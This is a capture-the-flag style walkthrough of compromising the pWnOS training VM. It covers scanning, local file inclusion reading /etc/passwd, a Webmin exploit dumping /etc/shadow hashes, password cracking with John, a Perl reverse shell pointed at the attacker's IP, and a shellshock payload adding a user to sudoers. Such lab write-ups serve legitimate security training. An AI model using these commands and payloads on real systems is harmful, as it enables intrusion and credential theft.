# pWnOS Walkthrough
***
## Description:
```
Some of you may have noticed this new pWnOS forum section. I created pWnOS as a virtual machine and 
Grendel was nice enough to let me post about it here. Here's a bit of information on pWnOS.

It's a linux virtual machine intentionally configured with exploitable services to provide you 
with a path to r00t. :)  Currently, the virtual machine NIC is configured in bridged networking, 
so it will obtain a normal IP address on the network you are connected to. 
You can easily change this to NAT or Host Only if you desire. A quick ping sweep will show the IP address of the virtual machine.

Sorry...no scenario/storyline with this one. 
I wasn't really planning to release it like this, so maybe for version 2.0 I'll be more creative. :) 
I'm anxious to get feedback so let me know how it goes or if you have questions. 

Thanks and good luck!
```
## Initial Discovery: 

```
[root~]# netdiscover -r 192.168.11.0/24
 Currently scanning: Finished!   |   Screen View: Unique Hosts                                                                                                                               
                                                                                                                                                                                             
 4 Captured ARP Req/Rep packets, from 4 hosts.   Total size: 240                                                                                                                             
 _____________________________________________________________________________
   IP            At MAC Address     Count     Len  MAC Vendor / Hostname      
 -----------------------------------------------------------------------------
 192.168.11.1    00:50:56:c0:00:08      1      60  Unknown vendor                                                                                                                            
 192.168.11.2    00:50:56:f1:96:6e      1      60  Unknown vendor                                                                                                                            
 192.168.11.146  00:0c:29:5e:18:c9      1      60  Unknown vendor                                                                                                                            
 192.168.11.254  00:50:56:ef:1d:17      1      60  Unknown vendor 
```

```
[root~]# nmap -sT -Pn -n -vv 192.168.11.146 -p- -sC

Starting Nmap 7.40 ( https://nmap.org ) at 2017-05-18 17:44 EDT
NSE: Loaded 116 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 2) scan.
Initiating NSE at 17:44
Completed NSE at 17:44, 0.00s elapsed
NSE: Starting runlevel 2 (of 2) scan.
Initiating NSE at 17:44
Completed NSE at 17:44, 0.00s elapsed
Initiating Connect Scan at 17:44
Scanning 192.168.11.146 [65535 ports]
Discovered open port 445/tcp on 192.168.11.146
Discovered open port 22/tcp on 192.168.11.146
Discovered open port 139/tcp on 192.168.11.146
Discovered open port 80/tcp on 192.168.11.146
Discovered open port 10000/tcp on 192.168.11.146
Completed Connect Scan at 17:44, 1.70s elapsed (65535 total ports)
NSE: Script scanning 192.168.11.146.
NSE: Starting runlevel 1 (of 2) scan.
Initiating NSE at 17:44
Completed NSE at 17:44, 0.60s elapsed
NSE: Starting runlevel 2 (of 2) scan.
Initiating NSE at 17:44
Completed NSE at 17:44, 0.01s elapsed
Nmap scan report for 192.168.11.146
Host is up, received user-set (0.00018s latency).
Scanned at 2017-05-18 17:44:01 EDT for 2s
Not shown: 65530 closed ports
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
Reason: 65530 conn-refused
PORT      STATE SERVICE          REASON
22/tcp    open  ssh              syn-ack
| ssh-hostkey: 
|   1024 e4:46:40:bf:e6:29:ac:c6:00:e2:b2:a3:e1:50:90:3c (DSA)
| ssh-dss AAAAB3NzaC1kc3MAAACBAOwshCAxYRqiD2tubJRFUr5VKIxpBXFSCcY+k5yLX3HE69zeoNmqeiOdUF3x7a/XDe3PtJllCkK2obDjVc6Z4F+VcUlmabxxqXjucvooABa8TopOW9BbASV/fw+FhQWOjQbSM6ydmtEmDsmjTPBepdtli913wWkpeCUgqwpiuxOlAAAAFQC0Ox8CknVMnK5ygvXhR8W8O6BZXQAAAIEAjV73aubnn+9K5QDG/+VPp97XY0U8zTEH7xtHMOllGh6teGB5376TGBVZj44BNW//wpHmDrk/6oZxAUtETKa4D/MPxQXt2BcZBYecKtw2UGb851wAgt5hMJksYpUeet/LzgfslGCorTaYkbahrkxEiU5fyTejO795rp+EaKym9+IAAACBAL2ZSPr5LPt1GsjQXfjQr24GhJPt+55ZM8L46fpkbVC9sc8HH7hkHfLh8XdNpL8HB3w360GdpLNhZOWeXF0q89Hsxl16Cmr7dkKEkbe3Z8b/7oFCltHB4+jcWHNjdBvndQJsLKfsOadHxoBAGOvAAddY48+K/J9cZzpNP1adlA0Y
|   2048 10:cc:35:45:8e:f2:7a:a1:cc:db:a0:e8:bf:c7:73:3d (RSA)
|_ssh-rsa AAAAB3NzaC1yc2EAAAABIwAAAQEA0quOF8Dt51RP2ygYuoEIZNRShOM28YV4MHPNurQjWtTPGuHyNPWmS/VPGv7OPe8XoKY9DQBnDX4wnvEHQdGmuNDM3epbpKLJvF5UZL3OZ8hg+2OUoAOzGGCn5qfOYFT8xXqGoR28zAfN20AYbR00fXtUC+RJLbeakQIpZ3CP3ixiAv7xyqEeYyVuccSt3M/L57JHvPAH5XyfFBphb+s3yHX1C32udjAHh1RfB+VzxNgwQvCB2Fz4opu3JJ6MPsfTO/m6j8fCQytzXD/V66R+wKYrn3adru9f1NJyJE6oURbHhawDs4Uxk8QQmcge2mGnjkhtWyIkUATbcyw4UmtQKw==
80/tcp    open  http             syn-ack
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html).
139/tcp   open  netbios-ssn      syn-ack
445/tcp   open  microsoft-ds     syn-ack
10000/tcp open  snet-sensor-mgmt syn-ack

Host script results:
|_clock-skew: mean: 11m29s, deviation: 0s, median: 11m29s
| nbstat: NetBIOS name: UBUNTUVM, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
| Names:
|   UBUNTUVM<00>         Flags: <unique><active>
|   UBUNTUVM<03>         Flags: <unique><active>
|   UBUNTUVM<20>         Flags: <unique><active>
|   \x01\x02__MSBROWSE__\x02<01>  Flags: <group><active>
|   MSHOME<1d>           Flags: <unique><active>
|   MSHOME<1e>           Flags: <group><active>
|   MSHOME<00>           Flags: <group><active>
| Statistics:
|   00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
|   00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
|_  00 00 00 00 00 00 00 00 00 00 00 00 00 00
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 12125/tcp): CLEAN (Couldn't connect)
|   Check 2 (port 33403/tcp): CLEAN (Couldn't connect)
|   Check 3 (port 29419/udp): CLEAN (Failed to receive data)
|   Check 4 (port 25803/udp): CLEAN (Failed to receive data)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb-os-discovery: 
|   OS: Unix (Samba 3.0.26a)
|   Computer name: ubuntuvm
|   NetBIOS computer name: 
|   Domain name: nsdlab
|   FQDN: ubuntuvm.NSDLAB
|_  System time: 2017-05-18T16:55:33-05:00
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
|_smbv2-enabled: Server doesn't support SMBv2 protocol

```
From the initial results and nse script we can see some services and was able to enumerate the SMB a bit gathering the domain name and version of Samba. 



### HTTP
Now moving to the web service on port 80, The page presented me with a message stating "Welcome to pWnOS homepage!" and a next button that lead me to a page that provided hint based on your skill level. I decided to run **Dirb** to see what other content is available that could help. 
![](https://github.com/ch33z-plz/Walkthrough/blob/master/images/pWnOS/main-page.PNG)


```
[root~]# dirb http://192.168.11.146/

-----------------
DIRB v2.22    
By The Dark Raver
-----------------

START_TIME: Thu May 18 18:07:15 2017
URL_BASE: http://192.168.11.146/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt

-----------------

GENERATED WORDS: 4612                                                          

---- Scanning URL: http://192.168.11.146/ ----
+ http://192.168.11.146/cgi-bin/ (CODE:403|SIZE:308)                                                                                                                                         
+ http://192.168.11.146/index (CODE:200|SIZE:295)                                                                                                                                            
+ http://192.168.11.146/index.php (CODE:200|SIZE:295)                                                                                                                                        
+ http://192.168.11.146/index1 (CODE:200|SIZE:1104)                                                                                                                                          
+ http://192.168.11.146/index2 (CODE:200|SIZE:156)                                                                                                                                           
==> DIRECTORY: http://192.168.11.146/php/                                                                                                                                                    
+ http://192.168.11.146/server-status (CODE:403|SIZE:313)                                                                                                                                    
                                                                                                                                                                                             
---- Entering directory: http://192.168.11.146/php/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.                        
    (Use mode '-w' if you want to scan it anyway)
                                                                               
-----------------
END_TIME: Thu May 18 18:07:18 2017
DOWNLOADED: 4612 - FOUND: 6

```
The php directory looked interesting, so I decided to check it out which lead me to a **phpMyAdmin** but required credentials. SO moving back to the index page, while fuzzing the page found that the Name parameter was vulnerable to Cross-Site Scripting but that isn't going to help getting in the box.
 
![](https://github.com/ch33z-plz/Walkthrough/blob/master/images/pWnOS/xss.PNG)

So I continued fuzzing the parameters and received the following error after putting a single tick on the back-end of the connect parameter: 

```
Warning: include(true\') [function.include]: failed to open stream: No such file or directory in /var/www/index1.php on line 18

Warning: include() [function.include]: Failed opening 'true\'' for inclusion (include_path='.:/usr/share/php:/usr/share/pear') in /var/www/index1.php on line 18
```
Which made me believe that this was vulnerable to a file inclusion. I attempted to see if I could grab the  **/etc/passwd**, it returned with no issue and gives use the users on the system, that may come in handy later down the road.

![](https://github.com/ch33z-plz/Walkthrough/blob/master/images/pWnOS/lfi-mainpage.PNG)

```
root:x:0:0:root:/root:/bin/bash 
daemon:x:1:1:daemon:/usr/sbin:/bin/sh 
bin:x:2:2:bin:/bin:/bin/sh sys:x:3:3:sys:/dev:/bin/sh 
sync:x:4:65534:sync:/bin:/bin/sync 
games:x:5:60:games:/usr/games:/bin/sh 
man:x:6:12:man:/var/cache/man:/bin/sh 
lp:x:7:7:lp:/var/spool/lpd:/bin/sh 
mail:x:8:8:mail:/var/mail:/bin/sh 
news:x:9:9:news:/var/spool/news:/bin/sh 
uucp:x:10:10:uucp:/var/spool/uucp:/bin/sh proxy:x:13:13:proxy:/bin:/bin/sh 
www-data:x:33:33:www-data:/var/www:/bin/sh backup:x:34:34:backup:/var/backups:/bin/sh 
list:x:38:38:Mailing List Manager:/var/list:/bin/sh 
irc:x:39:39:ircd:/var/run/ircd:/bin/sh 
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/bin/sh 
nobody:x:65534:65534:nobody:/nonexistent:/bin/sh 
dhcp:x:100:101::/nonexistent:/bin/false 
syslog:x:101:102::/home/syslog:/bin/false 
klog:x:102:103::/home/klog:/bin/false 
mysql:x:103:107:MySQL Server,,,:/var/lib/mysql:/bin/false 
sshd:x:104:65534::/var/run/sshd:/usr/sbin/nologin 
vmware:x:1000:1000:vmware,,,:/home/vmware:/bin/bash 
obama:x:1001:1001::/home/obama:/bin/bash 
osama:x:1002:1002::/home/osama:/bin/bash 
yomama:x:1003:1003::/home/yomama:/bin/bash
```

### Webmin

Not being able to get much else back from the site on port 80, I went back to my scan and noticed we had another web service on port 10000. Upon arrival I discovered it was Webmin! Doing some research for known exploits I came across this one on [[Exploit-db|https://www.exploit-db.com/exploits/2017/]], but instead of using the Perl script I decided to do it manually and verified it was vulnerable to a file inclusion by getting the passwd file again. For just giggles I wanted to see if there was a possibility of could grabbing the **/etc/shadow** file. 

**WHAT!!! NO F'ing WAY!!!** it actually returned the shadow file to me.

![](https://github.com/ch33z-plz/Walkthrough/blob/master/images/pWnOS/webmin-shadow.PNG)

```
root:$1$LKrO9Q3N$EBgJhPZFHiKXtK0QRqeSm/:14041:0:99999:7:::
daemon:*:14040:0:99999:7:::
bin:*:14040:0:99999:7:::
sys:*:14040:0:99999:7:::
sync:*:14040:0:99999:7:::
games:*:14040:0:99999:7:::
man:*:14040:0:99999:7:::
lp:*:14040:0:99999:7:::
mail:*:14040:0:99999:7:::
news:*:14040:0:99999:7:::
uucp:*:14040:0:99999:7:::
proxy:*:14040:0:99999:7:::
www-data:*:14040:0:99999:7:::
backup:*:14040:0:99999:7:::
list:*:14040:0:99999:7:::
irc:*:14040:0:99999:7:::
gnats:*:14040:0:99999:7:::
nobody:*:14040:0:99999:7:::
dhcp:!:14040:0:99999:7:::
syslog:!:14040:0:99999:7:::
klog:!:14040:0:99999:7:::
mysql:!:14040:0:99999:7:::
sshd:!:14040:0:99999:7:::
vmware:$1$7nwi9F/D$AkdCcO2UfsCOM0IC8BYBb/:14042:0:99999:7:::
obama:$1$hvDHcCfx$pj78hUduionhij9q9JrtA0:14041:0:99999:7:::
osama:$1$Kqiv9qBp$eJg2uGCrOHoXGq0h5ehwe.:14041:0:99999:7:::
yomama:$1$tI4FJ.kP$wgDmweY9SAzJZYqW76oDA.:14041:0:99999:7:::
```

Now that I have both the passwd and shadow file, I remember that SSH was available and maybe using  [John](http://www.openwall.com/john/) I can crack one of the users password that will allow access to ssh in. 

It took about 10 minutes using **rockyou.txt** wordlist for john to return the user **vmware** with the password **h4ckm3**

```
[root~/Documents/pWnOS]# unshadow passwd.txt shadow.txt > pwnos-pass.txt
Thu May 18:18:45:23
[root~/Documents/pWnOS]# john pwnos-pass.txt --wordlist=/usr/share/wordlists/rockyou.txt
Warning: detected hash type "md5crypt", but the string is also recognized as "aix-smd5"
Use the "--format=aix-smd5" option to force loading these as that type instead
Using default input encoding: UTF-8
Loaded 5 password hashes with 5 different salts (md5crypt, crypt(3) $1$ [MD5 128/128 AVX 4x3])
Press 'q' or Ctrl-C to abort, almost any other key for status
h4ckm3           (vmware)
1g 0:00:26:37 DONE (2017-05-18 19:13) 0.000626g/s 8978p/s 40751c/s 40751C/s      123d..*7¡Vamos!
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```
## Privilege Escalation

Now that I was able to SSH into the server and remembering that I found a phpMyAdmin login, I decided to check out the config file in to see if I would be able grab the credentials to login to the admin panel.

```
// The $cfg['Servers'] array starts with $cfg['Servers'][1].  Do not use $cfg['Servers'][0].
// You can disable a server config entry by setting host to ''.
$i++;
$cfg['Servers'][$i]['host']          = 'localhost'; // MySQL hostname or IP address
$cfg['Servers'][$i]['port']          = '';          // MySQL port - leave blank for default port
$cfg['Servers'][$i]['socket']        = '';          // Path to the socket - leave blank for default socket
$cfg['Servers'][$i]['connect_type']  = 'tcp';       // How to connect to MySQL server ('tcp' or 'socket')
$cfg['Servers'][$i]['extension']     = 'mysql';     // The php MySQL extension to use ('mysql' or 'mysqli')
$cfg['Servers'][$i]['compress']      = FALSE;       // Use compressed protocol for the MySQL connection
                                                    // (requires PHP >= 4.3.0)
$cfg['Servers'][$i]['controluser']   = '';          // MySQL control user settings
                                                    // (this user must have read-only
$cfg['Servers'][$i]['controlpass']   = '';          // access to the "mysql/user"
                                                    // and "mysql/db" tables).
                                                    // The controluser is also
                                                    // used for all relational
                                                    // features (pmadb)
$cfg['Servers'][$i]['auth_type']     = 'http';    // Authentication method (config, http or cookie based)?
$cfg['Servers'][$i]['user']          = 'root';      // MySQL user
$cfg['Servers'][$i]['password']      = '';          // MySQL password (only needed
                                                    // with 'config' auth_type)
$cfg['Servers'][$i]['only_db']       = '';          // If set to a db-name, only
                                                    // this db is displayed in left frame
                                                    // It may also be an array of db-names, where sorting order is relevant.
$cfg['Servers'][$i]['verbose']       = '';          // Verbose name for this host - leave blank to show the hostname

```

Thinking back to Webmin and how I was able to grab the shadow file it has to be running with elevated permissions, so to verify I checked out the **var** directory and my suspicions were correct the web application is running as root!! 

```
vmware@ubuntuvm:~$ ls -lah /var/
total 52K
drwxr-xr-x 15 root root  4.0K 2008-06-10 13:28 .
drwxr-xr-x 21 root root  4.0K 2008-06-10 06:37 ..
drwxr-xr-x  2 root root  4.0K 2008-06-10 06:28 backups
drwxr-xr-x  9 root root  4.0K 2008-06-10 07:07 cache
drwxr-xr-x 23 root root  4.0K 2008-06-10 07:08 lib
drwxrwsr-x  2 root staff 4.0K 2007-10-08 05:47 local
drwxrwxrwt  3 root root    60 2017-05-18 16:17 lock
drwxr-xr-x 11 root root  4.0K 2017-05-18 16:17 log
drwxrwsr-x  2 root mail  4.0K 2008-06-10 06:24 mail
drwxr-xr-x  2 root root  4.0K 2008-06-10 06:24 opt
drwxr-xr-x 11 root root   400 2017-05-18 18:28 run
drwxr-xr-x  5 root root  4.0K 2008-06-10 07:07 spool
drwxrwxrwt  2 root root  4.0K 2007-10-08 05:47 tmp
drwx------  2 root bin   4.0K 2008-06-10 13:31 webmin
drwxr-xr-x  3 root root  4.0K 2008-06-12 09:55 www

```
So now that I know that the Webmin is running as **root**, I just need to find a place to that I can write to and use the file inclusion to call that file. Looking back at the source code on Webmin I noticed it was using a .CGI. Doing so research I found that .[CGI](https://users.cs.cf.ac.uk/Dave.Marshall/PERL/node188.html#SECTION002012000000000000000) uses [perl]([perl](http://whatis.techtarget.com/fileformat/CGI-Common-gateway-interface-script), C#, or unix scripts. So I navigated to the /usr/share/webshells/perl directory and copied the perl reverse shell, changed the ip and port to 443, as well as the extension from pl to .cgi. Used wget to send it over to the web server. 

![](https://github.com/ch33z-plz/Walkthrough/blob/master/images/pWnOS/wget.PNG)

```
[root~/Documents/pWnOS]# cp /usr/share/webshells/perl/perl-reverse-shell.pl mine.cgi
Thu May 18:19:48:28
[root~/Documents/pWnOS]# nano mine.cgi

# Where to send the reverse shell.  Change these.
my $ip = '192.168.11.142';
my $port = 443;

```

Added executable permission to the file and using the Webmin exploit to call the reverse shell that I added to the vmware's home directory and once the shell connected I had root permission! ### **BOOM GAME OVER!!!**

![](https://github.com/ch33z-plz/Walkthrough/blob/master/images/pWnOS/reverse-shell.PNG)


## Privilege Escalation 2

Another method to privilege, while looking at the version of ubuntu it was quite outdate which made me think that it was possibly vulnerable to [shellshock](https://en.wikipedia.org/wiki/Shellshock_%28software_bug%29#CVE-2014-7186_and_CVE-2014-7187_Details). So tested the bash environment variable and my theory was correct.

```
vmware@ubuntuvm:~$ env X='() { :; }; echo "CVE-2014-6271 vulnerable"' bash -c date
CVE-2014-6271 vulnerable
Thu May 18 20:30:01 CDT 2017
vmware@ubuntuvm:~$ 
```

So I create a quick bash script with the extension of .CGI in the **/tmp** directory.

```
#!/bin/bash
print "Content-type: text/HMTL\n\n";
print "<HTML>\n";
print "<head><title>HEllo World!</title></head>\n";
print "<BODY>\n";
print "<h2>Hello World!</h2>\n";
```

Again I used the Webmin file inclusion to call the file I had created in the tmp directory and using [tamper data](https://addons.mozilla.org/en-US/firefox/addon/tamper-data/) I used  [shellshock](https://en.wikipedia.org/wiki/Shellshock_%28software_bug%29#CVE-2014-7186_and_CVE-2014-7187_Details) in the user-agent to add **vmware** to the **/etc/sudoers** file.

![](https://github.com/ch33z-plz/Walkthrough/blob/master/images/pWnOS/shellshock.PNG)


Once it executed I was able to `sudo su` and was root!! 

![](https://github.com/ch33z-plz/Walkthrough/blob/master/images/pWnOS/root-shellshock.PNG)

# THANKS
Thanks to **g0tm1lk** and the **vulnhub team** hosting this this vm and **bond00** for putting it together, it helped pass sometime on a bored day!


